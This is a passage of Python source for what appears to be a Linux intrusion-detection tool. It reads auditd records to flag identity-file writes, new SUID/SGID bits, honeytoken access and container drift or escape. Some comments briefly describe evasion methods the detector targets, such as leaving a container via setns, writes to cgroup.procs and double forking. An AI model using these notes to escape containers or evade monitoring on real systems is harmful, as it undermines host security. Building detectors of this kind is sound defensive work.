    at = next((float(m.group(1)) for line in ev if (m := _AUDIT_EVENT.search(line))), None)
    return at is not None and response.own_write(sc.get("pid"), sc.get("ppid"), sc.get("exe"), at)


LEFT_ALONE_SLACK_S = 0.05   # el reloj con que el núcleo pone el ctime va a saltos de hasta 10 ms


def _nobody_writing(fd: int) -> bool:
    """¿Nadie tiene ese fichero abierto (ni proyectado) para escribir? Lo dice el núcleo: solo concede una reserva de
    lectura (F_SETLEASE) si no hay ningún escritor. Se suelta en el acto, y su aviso va con una señal que por omisión no
    hace nada (la de siempre, SIGIO, termina el proceso)."""
    import fcntl
    import signal
    try:
        fcntl.fcntl(fd, fcntl.F_SETSIG, signal.SIGURG)
        fcntl.fcntl(fd, fcntl.F_SETLEASE, fcntl.F_RDLCK)
        fcntl.fcntl(fd, fcntl.F_SETLEASE, fcntl.F_UNLCK)
        return True
    except (OSError, AttributeError):
        return False


def _left_alone(ev: list[str]) -> list[str] | None:
    """Los ficheros de una llamada que los abrió para escribir y no cambió nada: siguen siendo el mismo inodo, sin un
    cambio (contenido, dueño, permisos o atributos: todos mueven el ctime) desde antes de la llamada, y nadie los tiene
    abiertos para escribir. None si algo cambió o no se sabe. Es lo que hace una herramienta de cuentas a la que piden
    lo que ya está (`usermod -aG` de un grupo que la cuenta ya tenía, en cada arranque)."""
    from arx.modules import fusefence, pkgtx
    f = pkgtx.facts(ev)
    if not f or f["sc"].get("success") != "yes":
        return None
    items = [p for p in f["paths"] if p.get("nametype") != "PARENT"]
    if not items or any(p.get("nametype") != "NORMAL" for p in items):
        return None
    names = pkgtx._files(f)
    if not names or len(names) != len(items):
        return None
    for p, path in zip(items, names):
        fd = fusefence.safe_open(path, follow=False)
        if fd is None:
            return None
        try:
            st = os.fstat(fd)
            if not stat.S_ISREG(st.st_mode) or (pkgtx._dev(st.st_dev), str(st.st_ino)) != (p.get("dev"), p.get("inode")) \
                    or st.st_ctime > f["at"] - LEFT_ALONE_SLACK_S or not _nobody_writing(fd) \
                    or os.fstat(fd).st_ctime_ns != st.st_ctime_ns:
                return None
        except OSError:
            return None
        finally:
            os.close(fd)
    return names


def read_auditd_events() -> list[dict]:
    from arx.modules import pkgaccounts, pkgtx  # perezoso: pkgtx importa este módulo
    events = []
    raw = _audit_new("arx_ident")
    pkgtx.remember(raw)  # los nombres de los inodos, también de lo que el tope de abajo deja fuera
    checker, plain, updates, now = pkgtx.Checker(), [], {}, time.time()
    made: list[tuple] = []   # lo que escribió una herramienta de cuentas lanzada por un paquete: lo decide el contenido
    foreign = False
    for ev in pkgtx.take_deferred() + raw[-MAX_EVENTS:]:  # lo que esperaba el cierre de una transacción, primero
        if _nothing_there(ev):
            continue
        state, verdict = pkgtx.judge(ev, checker)
        if state == "pending" and now - verdict["at"] < verdict.get("max", pkgtx.DEFER_MAX_S) \
                and pkgtx.defer(ev, verdict["at"]):
            continue  # el paquete dueño sigue en transacción: se decide cuando cierre, o en 5 min (high)
        if _own_identity_write(ev):
            continue  # Arx conteniendo o deshaciendo (usermod, la copia buena del vault): ya está en su incidente
        if state == "explained" and verdict.get("accounts"):
            made.append((ev, verdict))
            continue
        foreign = foreign or pkgaccounts.touches(ev)
        if state == "explained":
            update = updates.setdefault(verdict["key"], {**verdict, "files": [], "writers": [], "n": 0})
            update["files"] += [p for p in verdict["files"] if p not in update["files"]]
            update["writers"] += [w for w in (verdict["writer"],) if w not in update["writers"]]
            update["n"] += 1
        else:
            plain.append(ev)
    if foreign:
        pkgaccounts.taint()      # alguien más cambió las cuentas a la vez: lo nuevo no se atribuye al paquete
    if made and pkgaccounts.adopt(sorted({p for _ev, v in made for p in v["packages"]}),
                                  sorted({str(v.get("auid")) for _ev, v in made}),
                                  quits=any(v.get("quits") for _ev, v in made)):
        for _ev, verdict in made:
            update = updates.setdefault(verdict["key"], {**verdict, "files": [], "writers": [], "n": 0})
            update["files"] += [p for p in verdict["files"] if p not in update["files"]]
            update["writers"] += [w for w in (verdict["writer"],) if w not in update["writers"]]
            update["n"] += 1
            update["accounts"] = True
    else:
        plain += [ev for ev, _v in made]
    pkgtx.save_deferred()
    # Un mismo acto (quien, con qué programa, sobre qué fichero) son varias llamadas: `install` borra, abre, cambia
    # dueño, permisos y atributos. Eran seis avisos altos por un solo cambio legítimo (servidor de pruebas, despliegue
    # de D2): ahora es uno, con las acciones en su detalle.
    acts: dict[tuple, dict] = {}
    for line, ev in zip(_audit_text(plain), plain):
        try:
            paths = [p for p in pkgtx.file_names(ev) if isinstance(p, str)][:4]
        except Exception:  # noqa: BLE001
            paths = []
        sc = next(({k: _audit_value(k, v) for k, v in _AUDIT_FIELD.findall(x)} for x in ev
                   if x.startswith("type=SYSCALL")), {})
        # un acto es una ejecución de un programa (su pid y su ejecutable) en la sesión de alguien
        key = (sc.get("pid"), sc.get("exe"), sc.get("auid"), sc.get("ses")) if sc.get("pid") else (line,)
        a = acts.setdefault(key, {"line": line, "paths": [], "verbs": [], "n": 0, "exe": sc.get("exe", "?"), "evs": []})
        a["n"] += 1
        a["evs"].append(ev)
        a["paths"] += [p for p in paths if p not in a["paths"]][:4 - len(a["paths"])]
        if (m := _AUDIT_VERB.search(line)):
            what = f"{m.group(1)} {paths[0]}" if paths and len(a["paths"]) > 1 else m.group(1)
            if what not in a["verbs"]:
                a["verbs"].append(what)
    for a in acts.values():
        line = a["line"]
        more = a["verbs"][1:]
        same: list[str] = []
        for ev in a["evs"]:
            try:
                left = _left_alone(ev)
            except Exception as _err:  # noqa: BLE001 - lo que no se puede comprobar avisa como siempre
                vitals.swallowed("sensors.read_auditd_events", _err)
                left = None
            if left is None:
                same = []
                break
            same += [p for p in left if p not in same]
        if same:
            events.append({"sev": "info", "kind": "auditd", "acts": a["n"],
                           "detail": tr("{exe} opened {files} for writing and changed nothing", exe=a["exe"],
                                        files=", ".join(same[:6]))[:400],
                           "why": tr("the files are as they were before it opened them, and nobody has them open for "
                                     "writing"),
                           "target": {"paths": same[:4]},
                           "fp_key": f"auditd|unchanged|{a['exe']}|{','.join(sorted(same))}"[:400]})
            continue
        detail = tr("auditd · identity: {line}", line=line) + \
            (tr(" (and in the same act: {verbs})", verbs=", ".join(more)) if more else "")
        events.append({"sev": "high", "kind": "auditd", "detail": detail[:400], "acts": a["n"],
                       "fp_key": "auditd|" + f"auditd · identidad: {line}"[:400],
                       # las rutas, para su técnica ATT&CK (authorized_keys → T1098.004, sudoers → T1548.003…)
                       **({"target": {"paths": a["paths"]}} if a["paths"] else {}),
                       "why": tr("write/attribute change on an identity or privilege file")})
    for u in updates.values():
        # lo que dpkg y los scripts de mantenimiento del paquete firmado dueño del fichero escribieron dentro de su
        # transacción: no abre un high (piloto d13, sudo). Queda a la vista, y la integridad sigue comparando el contenido
        events.append({"sev": "info", "kind": "auditd",
                       "detail": tr("package update {package} ({version}): the package manager and the package's "
                                    "scripts wrote {files}", package=u["package"], version=u["version"],
                                    files=", ".join(u["files"][:6]))[:400],
                       "why": tr("written inside the transaction of the signed package that owns the files; the "
                                 "content is still checked against the baseline"),
                       "target": {"package": u["package"], "version": u["version"], "files": u["files"],
                                  "writers": u["writers"], "events": u["n"], "packages": u["packages"],
                                  **({"accounts": True} if u.get("accounts") else {})},
                       "fp_key": f"auditd|package|{u['key']}"})
    canary_events = _audit_new("arx_canary")[-MAX_EVENTS:]
    if canary_events:   # 0.1.2 · canarios: quién abrió un cebo con eco, para la historia de su eco externo
        try:
            from arx.modules import canaries
            canaries.note_audit(canary_events)
            # H13: lo que hace el propio Arx (el guardián comprueba sus cebos) no es un acceso de nadie
            canary_events = [ev for ev in canary_events
                             if not ((a := canaries.audit_fields(ev)) is not None and canaries.own_event(a))]
        except Exception as _err:  # noqa: BLE001 - la historia suma; el aviso de abajo sale igual
            vitals.swallowed("sensors.read_auditd_events", _err)
            pass
    key_events = _audit_new(CANARYKEY_KEY)[-MAX_EVENTS:]
    if key_events:   # 0.1.2 · canarios (R5): una lectura ajena de la llave de los cebos con eco
        try:
            from arx.modules import canaryecho
            events += canaryecho.note_key_read(key_events)
        except Exception as _err:  # noqa: BLE001
            vitals.swallowed("sensors.read_auditd_events", _err)
            pass
    for line in _audit_text(canary_events):
        try:   # 0.1.2 · canarios (X4): la ruta de un cebo de eco, por su id
            from arx.modules import canaries
            line = canaries.redact(line)
        except Exception as _err:  # noqa: BLE001
            vitals.swallowed("sensors.read_auditd_events", _err)
            pass
        events.append({"sev": "high", "kind": "canary", "detail": tr("canary accessed · {line}",
                                                                     line=line)[:400],
                       "fp_key": "canary|" + f"señuelo accedido · {line}"[:400],
                       "why": tr("nobody legitimate opens a honeytoken: the access came from the "
                                 "process shown")})
    return events


PAIR_YOUNG_S = AUDIT_YOUNG_S + 0.5   # hasta cuándo puede faltar por leer el evento que nombra a otro: va justo detrás,
#                                      y el último del registro no se lee mientras sea reciente


def _syscall_of(ev: list[str]) -> dict:
    """Los campos del registro SYSCALL de un evento."""
    return next(({k: _audit_value(k, v) for k, v in _AUDIT_FIELD.findall(line)} for line in ev
                 if line.startswith("type=SYSCALL")), {})


def _named_in(events: list[list[str]]) -> dict:
    """{(dev, inodo): {(ruta, pid, programa)}} de las rutas absolutas que dan los eventos."""
    names: dict = {}
    for ev in events:
        sc = None
        for line in ev:
            if not line.startswith("type=PATH"):
                continue
            p = {k: _audit_value(k, v) for k, v in _AUDIT_FIELD.findall(line)}
            name = p.get("name") or ""
            if p.get("nametype") != "PARENT" and p.get("inode") and name.startswith("/") \
                    and not name.startswith("/proc/"):
                sc = sc or _syscall_of(ev)
                names.setdefault((p.get("dev"), p["inode"]), set()).add(
                    (os.path.normpath(name), sc.get("pid"), sc.get("exe")))
    return names


def _may_be_named_yet(ev: list[str]) -> bool:
    """¿Es tan reciente que el evento que nombra su fichero puede no haberse leído aún?"""
    m = next((m for line in ev if (m := _AUDIT_EVENT.search(line))), None)
    return m is not None and 0 <= time.time() - float(m.group(1)) < PAIR_YOUNG_S


def _all_names_here(path: str, st) -> bool:
    """¿Están en la carpeta de `path` todos los nombres de ese fichero? (mail-lock, mail-unlock y mail-touchlock de Debian
    son uno solo). Si no, tiene otro en un sitio que no se sabe."""
    if st.st_nlink == 1:
        return True
    try:
        with os.scandir(os.path.dirname(path)) as it:
            return sum(1 for x in it if x.inode() == st.st_ino and x.stat(follow_symlinks=False).st_dev == st.st_dev) \
                == st.st_nlink
    except OSError:
        return False


def _name_of_inode(ev: list[str], names: dict) -> str | None:
    """La ruta del fichero de un evento sin nombre, si otro evento la dijo y sigue siendo ese fichero, sin otro nombre
    en otra carpeta: containerd pone el modo de cada fichero de una imagen dos veces, por su descriptor y por su ruta.
    El nombre vale si lo dio el mismo proceso con el mismo programa."""
    from arx.modules import pkgtx
    sc = _syscall_of(ev)
    who = (sc.get("pid"), sc.get("exe"))
    for p in (pkgtx.facts(ev) or {}).get("paths", ()):
        if p.get("nametype") == "PARENT":
            continue
        ident = (p.get("dev"), p.get("inode"))
        for path in sorted(path for path, *by in names.get(ident, ()) if tuple(by) == who and all(who)):
            try:
                st = os.lstat(path)
            except OSError:
                continue
            if (pkgtx._dev(st.st_dev), str(st.st_ino)) == ident and stat.S_ISREG(st.st_mode) \
                    and _all_names_here(path, st):
                return path
    return None


_LAYER_ROOTS = ("fs", "diff", "rootfs")   # la raíz de una capa: containerd, containers/storage y docker, incus y lxc
_LAYER_ENTRIES = 50_000                   # cuántas entradas se miran por barrido buscando los que faltan


def _name_from_layers(events: list[list[str]], names: dict, shut: dict) -> None:
    """Añade a `names` los ficheros de una imagen a los que ningún evento dio nombre (k3s 1.37 con containerd: a algunos
    les falta el de la ruta). Se buscan por su inodo donde el mismo proceso, con el mismo programa, estaba dejando los
    otros: primero en esas carpetas y después en la capa entera. Solo en un almacén al que ninguna cuenta del host llega."""
    from arx.modules import containers, pkgtx
    wanted: dict = {}
    for ev in events:
        if any(isinstance(p, str) for p in pkgtx.file_names(ev)):
            continue
        sc = _syscall_of(ev)
        who = (sc.get("pid"), sc.get("exe"))
        for p in (pkgtx.facts(ev) or {}).get("paths", ()):
            ident = (p.get("dev"), p.get("inode"))
            if p.get("nametype") != "PARENT" and all(ident) and all(who) \
                    and not any(tuple(by) == who for _path, *by in names.get(ident, ())):
                wanted.setdefault(ident[1], set()).add((ident[0], who))
    writers = {who for hits in wanted.values() for _dev, who in hits}
    near, layers = {}, {}
    for path, *by in {hit for hits in names.values() for hit in hits} if wanted else ():
        if tuple(by) not in writers or not containers.shut_store(path, shut):
            continue
        near[os.path.dirname(path)] = None
        parts = path.split("/")
        cut = next((n for n, part in enumerate(parts[:-1]) if part in _LAYER_ROOTS
                    and containers.shut_store("/".join(parts[:n + 1]), shut)), None)
        if cut:
            layers["/".join(parts[:cut + 1])] = None
    left = _LAYER_ENTRIES
    for whole, start in ((False, near), (True, layers)):
        todo = list(start)
        while todo and wanted and left > 0:
            try:
                with os.scandir(todo.pop()) as it:
                    for x in it:
                        left -= 1
                        if left <= 0:
                            break
                        if x.is_dir(follow_symlinks=False):
                            todo += [x.path] if whole else ()
                        elif (ino := str(x.inode())) in wanted:
                            for dev, who in wanted.pop(ino):      # que sea ese fichero lo comprueba quien usa el nombre
                                names.setdefault((dev, ino), set()).add((x.path, *who))
            except OSError:
                continue


def read_privbit_events(events: list[list[str]] | None = None, known: dict | None = None) -> list[dict]:
    """W12: un SUID o un SGID que se acaba de poner (regla `arx_privbit`), aunque el fichero ya no exista cuando se
    lee el evento. Lo del gestor de paquetes dentro de su transacción (instalar sudo, passwd) no cuenta: lo juzga
    pkgtx como las escrituras de identidad. Lo que la base ya conoce, tampoco. Misma huella que el recorrido de cada
    hora: el mismo binario no avisa dos veces. Se miran todos los del barrido; de los que no caben en MAX_EVENTS avisos,
    uno los resume. El que aún no tiene nombre y acaba de pasar se deja en la cola para el barrido siguiente."""
    from arx.modules import baseline, boxpkg, containers, pkgtx  # perezosos: importan este módulo
    live, events = events is None, _audit_new(PRIVBIT_KEY) if events is None else events
    if not events:
        return []
    inode_names, later = _named_in(events), []
    if known is None:
        sets = (baseline.load() or {}).get("sets") or {}
        known = {"suid": set(sets.get("suid_binaries") or ()), "sgid": set(sets.get("sgid_binaries") or ())}
    checker, out, seen, shut = pkgtx.Checker(), [], set(), {}
    _name_from_layers(events, inode_names, shut)
    for ev in events:
        sc = _syscall_of(ev)
        if sc.get("success") != "yes":
            continue
        mode = setid.mode_of(sc, ev)
        if not mode & 0o6000:
            continue
        # en un directorio el SUID no hace nada y el SGID solo hereda el grupo (`chmod g+s /srv/compartido`, el
        # `install -d -m2750 /var/log/exim4` de un paquete): lo dice el modo que apuntó el núcleo en el propio evento,
        # también cuando fue sobre un descriptor y no hay ruta que mirar
        is_dir = pkgtx.touched_directory(ev)
        if is_dir:
            continue
        state, _verdict = pkgtx.judge(ev, checker)
        if state in ("explained", "pending"):
            continue          # el gestor de paquetes, en su transacción
        inside = boxpkg.set_id_in_box(ev)
        if inside and inside.get("wait") and live:
            later.append(ev)
            continue
        if inside and inside.get("package"):
            continue          # el sudo o el passwd de un contenedor, tal como lo trae su paquete
        if inside and inside.get("path"):
            out += _set_id_in_box(sc, mode, inside, seen)
            continue
        names = [p for p in pkgtx.file_names(ev) if isinstance(p, str)]
        if not names and pkgtx.manager_in_transaction(ev, checker):
            continue          # dpkg con fchmod sobre su .dpkg-new: sin ruta, pero es el gestor dentro de su transacción
        if not names and (path := _name_of_inode(ev, inode_names)):
            names = [path]
        if not names and live and _may_be_named_yet(ev):
            later.append(ev)
            continue
        names = names or ["?"]
        if temporary := setid.unnamed(sc, ev):
            names = [f"{names[0]}/{temporary}"]
        if image := _into_boot_image(ev, sc, mode, checker):
            if not any(os.path.lexists(p) for p in (*names, image["to"])):
                out += _set_id_in_image(sc, image, seen)
                continue
            if live and image["alive"] and 0 <= time.time() - image["at"] < IMAGE_BUILD_S:
                later.append(ev)      # aún la está armando: se mira cuando acabe
                continue
        exe, who = sc.get("exe", "?"), f"pid {sc.get('pid', '?')}, uid {sc.get('uid', '?')}"
        # el acto (su número de evento de auditd): otro chmod sobre la misma ruta es OTRA vez, aunque la huella sea la
        # misma (medido con Atomic Red Team: el mismo /tmp/evilBinary replantado dentro de la hora no avisaba)
        act = next((m.group(1) for line in ev if (m := _AUDIT_ID.search(line))), None)
        for path in names[:2]:
            if containers.shut_store(path, shut):
                continue      # el motor desempaqueta una imagen: su sudo y su passwd no los ejecuta nadie del host
            gone = "" if os.path.lexists(path) else tr(" (already gone)")
            try:   # sin modo en el evento, lo que haya ahora en esa ruta
                if is_dir is None and stat.S_ISDIR(os.lstat(path).st_mode):
                    continue
            except OSError:
                pass
            for bit, kind, sev, setname in ((0o4000, "suid_new", "crit", "suid"), (0o2000, "sgid_new", "high", "sgid")):
                if not mode & bit or path in known[setname] or (kind, path) in seen:
                    continue
                seen.add((kind, path))
                label = "SUID" if kind == "suid_new" else "SGID"
                out.append({
                    "sev": sev, "kind": kind,
                    "detail": tr("{label} set on {p} by {exe} ({who}){gone}", label=label, p=path, exe=exe, who=who,
                                 gone=gone),
                    "why": tr("whoever runs it does so with its owner's permissions, usually root") if kind == "suid_new"
                    else tr("whoever runs it gets its group's permissions (shadow, docker, disk…)"),
                    "target": {"path": path, "exe": exe, "pid": int(sc["pid"]) if str(sc.get("pid", "")).isdigit()
                               else None, "uid": sc.get("uid"), **({"act": act} if act else {})},
                    "set": f"{setname}_binaries", "item": path,
                    "fp_key": f"suid_new|binario SUID nuevo: {path}" if kind == "suid_new" else f"sgid_new|{path}"})
    if later:
        _audit_pending[PRIVBIT_KEY] = later + _audit_pending.get(PRIVBIT_KEY, [])
    return _summed_up(out)


IMAGE_BUILD_S = 900      # lo que se espera a que acabe de armarse una imagen de arranque
_IMAGE_ROOM = re.compile(r"^/[^\0]*/mkinitramfs_[A-Za-z0-9]{6}/")
_PACKAGED = re.compile(r"^/(?:usr|bin|sbin|lib|lib64)/")   # solo ahí se mira el origen: un argumento puede nombrar lo que sea
_PROCTITLE = re.compile(r"\bproctitle=(\S+)")
PROCTITLE_MAX = 128      # lo que el kernel guarda de los argumentos: con todo lleno pueden faltar


def _argv_of(ev: list[str]) -> list[str]:
    """Los argumentos del proceso, del propio evento; vacío si no vienen o pueden venir cortados."""
    found = next((m.group(1) for line in ev if line.startswith("type=PROCTITLE") and (m := _PROCTITLE.search(line))), "")
    raw = _audit_value("proctitle", found)
    return raw.split("\0") if raw and len(os.fsencode(raw)) < PROCTITLE_MAX - 1 else []


def _into_boot_image(ev: list[str], sc: dict, mode: int, checker) -> dict | None:
    """¿Es la copia de un programa de paquete que hace la herramienta que arma la imagen de arranque en su carpeta de trabajo
    (el ntfs-3g de Debian es set-uid y su guion lo mete tal cual)? Solo si se vio en tiempo real que cuelga de ella, y ella,
    `cp` y el programa copiado son los de su paquete firmado, sin tocar, con esos mismos permisos: {"from", "to", "at", "alive"}."""
    from arx.modules import pkgtx, procring
    exe = sc.get("exe", "")
    if os.path.basename(exe) not in ("cp", "gnucp") or sc.get("uid") != "0":     # gnucp: el de Ubuntu 26.04
        return None
    paths = [a for a in _argv_of(ev)[1:] if not a.startswith("-")]
    if len(paths) != 2 or not _PACKAGED.match(paths[0]) or not _IMAGE_ROOM.match(paths[1]) or ".." in paths[1].split("/"):
        return None
    try:
        at = (pkgtx.facts(ev) or {})["at"]
        image = procring.image_build(int(sc["pid"]), int(sc["ppid"]), at)
        source = os.path.realpath(paths[0])
        st = os.stat(source)
    except (OSError, KeyError, ValueError):
        return None
    if not image or not stat.S_ISREG(st.st_mode) or stat.S_IMODE(st.st_mode) != mode & 0o7777:
        return None
    if not all(checker.tool(os.path.realpath(p)) for p in dict.fromkeys((exe, source, *image["ran"]))):
        return None
    return {"from": source, "to": paths[1], "at": at, "alive": image["alive"]}


def _set_id_in_image(sc: dict, image: dict, seen: set) -> list[dict]:
    """Queda apuntado, sin alarma: la carpeta de trabajo se borra al acabar, y si algo quedara lo ve el recorrido."""
    source = image["from"]
    if ("image", source) in seen:
        return []
    seen.add(("image", source))
    return [{"sev": "info", "kind": "suid_new",
             "detail": tr("{p} was copied, with its SUID or SGID bit, into the boot image that was being built", p=source),
             "why": tr("the tool that builds the boot image does it, as its package brings it"),
             "target": {"by": "mkinitramfs", "from": source, "exe": sc.get("exe", "?"), "uid": sc.get("uid"),
                        "pid": int(sc["pid"]) if str(sc.get("pid", "")).isdigit() else None},
             "fp_key": f"suid_new|boot image|{source}"}]


def _set_id_in_box(sc: dict, mode: int, inside: dict, seen: set) -> list[dict]:
    """El aviso de un SUID o SGID que el root de un contenedor puso en un fichero suyo: con los permisos de ese root, no con
    los del host. Va sin la ruta como si fuera del host, para que aceptarlo no valga para el fichero de aquí."""
    from arx.modules import containers
    box, path, out = containers.labelled(inside["box"]), inside["path"], []
    for bit, kind, label in ((0o4000, "suid_new", "SUID"), (0o2000, "sgid_new", "SGID")):
        key = (kind, box["id"], path)
        if not mode & bit or key in seen:
            continue
        seen.add(key)
        out.append({
            "sev": "med", "kind": kind, "container": box,
            "detail": tr("{label} set on {p} inside the container {container} by {exe} (pid {pid})", label=label, p=path,
                         container=containers.describe(box), exe=sc.get("exe", "?"), pid=sc.get("pid", "?")),
            "why": tr("no package of that container brings it like this: it gives the permissions of the container's root, "
                      "not those of this host's"),
            "target": {"container": box.get("name") or box["id"], "inner": path, "exe": sc.get("exe", "?"),
                       "pid": int(sc["pid"]) if str(sc.get("pid", "")).isdigit() else None, "uid": sc.get("uid")},
            "fp_key": f"{kind}|container {box['id']}|{path}"})
    return out


def _summed_up(found: list[dict]) -> list[dict]:
    """Los MAX_EVENTS más graves, y uno con los demás: ninguno se calla."""
    if len(found) <= MAX_EVENTS:
        return found
    found = sorted(found, key=lambda f: (f["sev"] == "info", f["kind"] != "suid_new"))
    out, rest = found[:MAX_EVENTS], found[MAX_EVENTS:]
    paths = sorted({f["target"].get("path") or f["target"].get("by")
                    or f"{f['target']['container']}:{f['target']['inner']}" for f in rest})
    shown = ", ".join(paths[:10]) + (tr(" and {n} more", n=len(paths) - 10) if len(paths) > 10 else "")
    return [*out, {"sev": rest[0]["sev"], "kind": rest[0]["kind"], "why": rest[0]["why"],
                   "detail": tr("SUID or SGID set on {n} more files at the same time: {files}", n=len(paths), files=shown),
                   "target": {"paths": paths},
                   "fp_key": f"{rest[0]['kind']}|" + hashlib.sha256("\0".join(paths).encode("utf-8", "replace")).hexdigest()}]


def collect_events() -> list[dict]:
    """Todos los eventos NUEVOS de sensores disponibles, normalizados."""
    return (read_falco_events() + read_auditd_events() + read_denied_opens() + read_ptrace_events() + read_privbit_events()
            + read_auth_log() + detect_port_scan() + detect_reverse_shell())


# ── contenedores: ejecutar lo que no venía en la imagen (W2, 0.1.0) ─────────
# Una imagen no cambia: un ejecutable que aparece en la capa escribible del contenedor y se ejecuta lo puso alguien
# después (un dropper, un minero, la herramienta de un atacante). Es la señal más fiable dentro de un contenedor. Lo
# que una imagen hace de forma legítima al arrancar (instalar algo, compilar) se aprende por imagen, mientras Arx aprende
# o con `arx accept`, y no vuelve a avisar. Cada proceso se evalúa una vez en su vida.
_DRIFT_TMP = ("/tmp/", "/dev/shm/", "/var/tmp/", "/run/")
_drift_seen: dict[tuple, tuple | None] = {}   # (pid, arranque, exe) → (box, imagen, deriva, capa, volumen, cómo) o None
_in_system: set[tuple] = set()                 # de esos, los de un contenedor de sistema (Incus, LXC, nspawn)
_image_flags: dict[str, set] = {"rootless": set(), "undecided": set()}  # del último recorrido


def image_flags() -> dict[str, set]:
    """Imágenes de contenedores sin root y aquellas cuyo drift no se puede decidir (sin capa escribible legible)."""
    return _image_flags


def _stat_of(proc_root: str, name: str) -> tuple[int | None, int | None]:
    """(padre, arranque en ticks) de /proc/<pid>/stat; (None, None) si el proceso ya no está."""
    if proc_root == "/proc":   # 0.1.2 (04-M5): una lectura por barrido, compartida
        from arx.modules import proctable
        f = proctable.stat_fields(int(name))
        try:
            return (int(f[1]), int(f[19])) if f else (None, None)
        except (ValueError, IndexError):
            return None, None
    try:
        with open(f"{proc_root}/{name}/stat", encoding="utf-8", errors="replace", newline="\n") as fh:
            f = fh.read().rsplit(")", 1)[1].split()
        return int(f[1]), int(f[19])
    except (OSError, ValueError, IndexError):
        return None, None


def container_drift_items(proc_root: str = "/proc") -> list[str]:
    """«imagen|ruta» de lo que corre ahora fuera de su imagen: lo que la base aprende mientras se aprende."""
    return sorted({f"{d['image']}|{d['exe']}" for d in _drift_scan(proc_root)})


def container_exec_items(proc_root: str = "/proc") -> list[str]:
    """«imagen|ruta» de lo que corre en contenedores y SÍ venía en su imagen (o no se sabe): se aprende por imagen y
    nunca se compara con los paquetes del host (/usr/bin/node de una imagen no es el del host)."""
    return sorted({f"{d['image']}|{d['exe']}" for d in container_processes(proc_root) if not d["drift"]})


def container_pids(proc_root: str = "/proc") -> set[int]:
    """Los pids que corren dentro de un contenedor de aplicación (no nspawn/LXC de sistema)."""
    return {d["pid"] for d in container_processes(proc_root)}


def _drift_scan(proc_root: str = "/proc") -> list[dict]:
    """Lo que corre en un contenedor fuera de su imagen."""
    return [d for d in container_processes(proc_root) if d["drift"]]


def container_processes(proc_root: str = "/proc") -> list[dict]:
    """Cada proceso de un contenedor de aplicación: {pid, exe, box, image, drift, admin}. Una vez por barrido: lo usan
    la muestra (executables, container_exec, container_drift) y el detector."""
    from arx.modules import sweepcache
    return sweepcache.memo(("containers", proc_root), lambda: _container_scan_now(proc_root)) or []


def only_in_systems(exe: str) -> bool:
    """¿La última pasada vio ese programa en un contenedor de sistema y en ningún proceso del host? Si también corría en el
    host, o no se vio, lo que se diga de él es del host."""
    seen = [key in _in_system for key, hit in list(_drift_seen.items()) if key[2] == exe and hit is None]
    return bool(seen) and all(seen)


def _container_scan_now(proc_root: str) -> list[dict]:
    from arx.modules import boxident, containers, kshield, proctable
    _in_system.intersection_update(_drift_seen)
    boxident.begin({hit[1] for hit in _drift_seen.values() if hit})
    waiting: set[tuple] = set()   # lo que este barrido no llegó a decidir: en el siguiente
    live = proc_root == "/proc"   # 0.1.2 (04-M5): pids, ejecutables y stat de la pasada única del barrido
    try:
        entries = [str(p) for p in proctable.pids()] if live else os.listdir(proc_root)
    except OSError:
        return []
    alive, out = set(), []
    flags: dict[str, set] = {"rootless": set(), "undecided": set()}
    outside: list[tuple] = []   # (pid, padre, inicio, exe) de lo que no está en ningún contenedor (revisión S10)
    pid_box: dict[int, dict] = {}
    for name in entries:
        if not name.isdigit():
            continue
        try:
            link = proctable.exe_link(int(name)) if live else os.readlink(f"{proc_root}/{name}/exe")
        except OSError:
            continue
        if link is None:
            continue
        exe = link.removesuffix(" (deleted)")
        if exe in kshield.SEALED_NAMES and kshield.sealed_runtime(proc_root, int(name)):
            continue   # el runtime del host, que prepara el contenedor: ni es de su imagen ni ha salido de él
        parent, start = _stat_of(proc_root, name)
        key = (int(name), start, exe)
        alive.add(key)
        if key not in _drift_seen:
            box = containers.verify(int(name), containers.identify(_read_text(f"{proc_root}/{name}/cgroup")),
                                    proc_root)
            if box is None or box.get("runtime") in containers.SYSTEM_CONTAINERS:
                _drift_seen[key] = None
                if box is not None:
                    _in_system.add(key)
            else:
                upper, image = containers.layers(int(name), box)
                drift, volume, how = containers.drifted(exe, upper), None, None
                if not drift:  # no está en la capa: ¿vive en un volumen o montaje escribible?
                    volume = containers.volume_of(int(name), box, exe)
                    drift = True if volume else drift
                if drift is None:   # 0.1.3 (B57): un almacén sin capa que mirar: por la fecha o por el resumen
                    drift, how, done = boxident.decide(int(name), box, image, exe)
                    if not done:
                        waiting.add(key)
                _drift_seen[key] = (box, image, drift, upper, volume, how)
        hit = _drift_seen.get(key)
        if not hit:
            outside.append((int(name), parent, start, exe))
        if hit:
            box, image, drift, upper, volume, how = hit
            pid_box[int(name)] = {"box": box, "image": image}
            if box.get("rootless"):
                flags["rootless"].add(image)
            if drift is None:
                flags["undecided"].add(image)
            # docker/kubectl exec: el padre está fuera del contenedor. El init del contenedor también tiene el padre
            # fuera (el shim), pero si el init pasa a ejecutar algo soltado después no lo lanzó ningún administrador.
            admin = bool(drift) and (parent is not None and _ns_pid(proc_root, name) != 1
                                     and containers.identify(_read_text(f"{proc_root}/{parent}/cgroup")) is None)
            out.append({"pid": int(name), "exe": exe, "box": box, "image": image, "drift": bool(drift),
                        "admin": admin, "upper": upper, "start": start, "volume": volume, "how": how})
    boxident.flush()
    for key in (set(_drift_seen) - alive) | waiting:
        _drift_seen.pop(key, None)
        _in_system.discard(key)
    _image_flags.update(flags)
    # S10: tras `setns` al host, escribir el propio pid en el cgroup.procs de una unidad del host antes del exec dejaba
    # el proceso fuera de todo contenedor. Su padre sigue dentro: un proceso fuera de los contenedores cuyo padre está
    # en uno ha salido de él (nada legítimo lo hace: `docker exec` entra, no sale)
    moved = [{"pid": pid, "exe": exe, "box": pid_box[parent]["box"], "image": pid_box[parent]["image"],
              "start": start, "parent": parent}
             for pid, parent, start, exe in outside if parent in pid_box]
    # ronda 3 (S10): con un doble fork o setsid el padre pasa a ser el shim o systemd; por eso se miran también los
    # espacios de nombres. Un proceso fuera de todo cgroup de contenedor que comparte un espacio de nombres PROPIO de
    # un contenedor (no el del host: montajes, pids, red, uts, ipc o cgroup) es de ese contenedor y ha salido de él.
    seen = {m["pid"] for m in moved}
    owners = _container_namespaces(proc_root, pid_box)
    for pid, parent, start, exe in outside:
        if pid in seen or not owners or not _adopted_parent(proc_root, parent):
            continue   # un administrador que entra con nsenter desde su sesión, o un plugin CNI: su padre es del host
        key = (pid, start, exe)
        if key not in _ns_seen:
            _ns_seen[key] = next((owners[ns] for ns in _namespaces(proc_root, pid) if ns in owners), None)
        hit = _ns_seen.get(key)
        if hit:
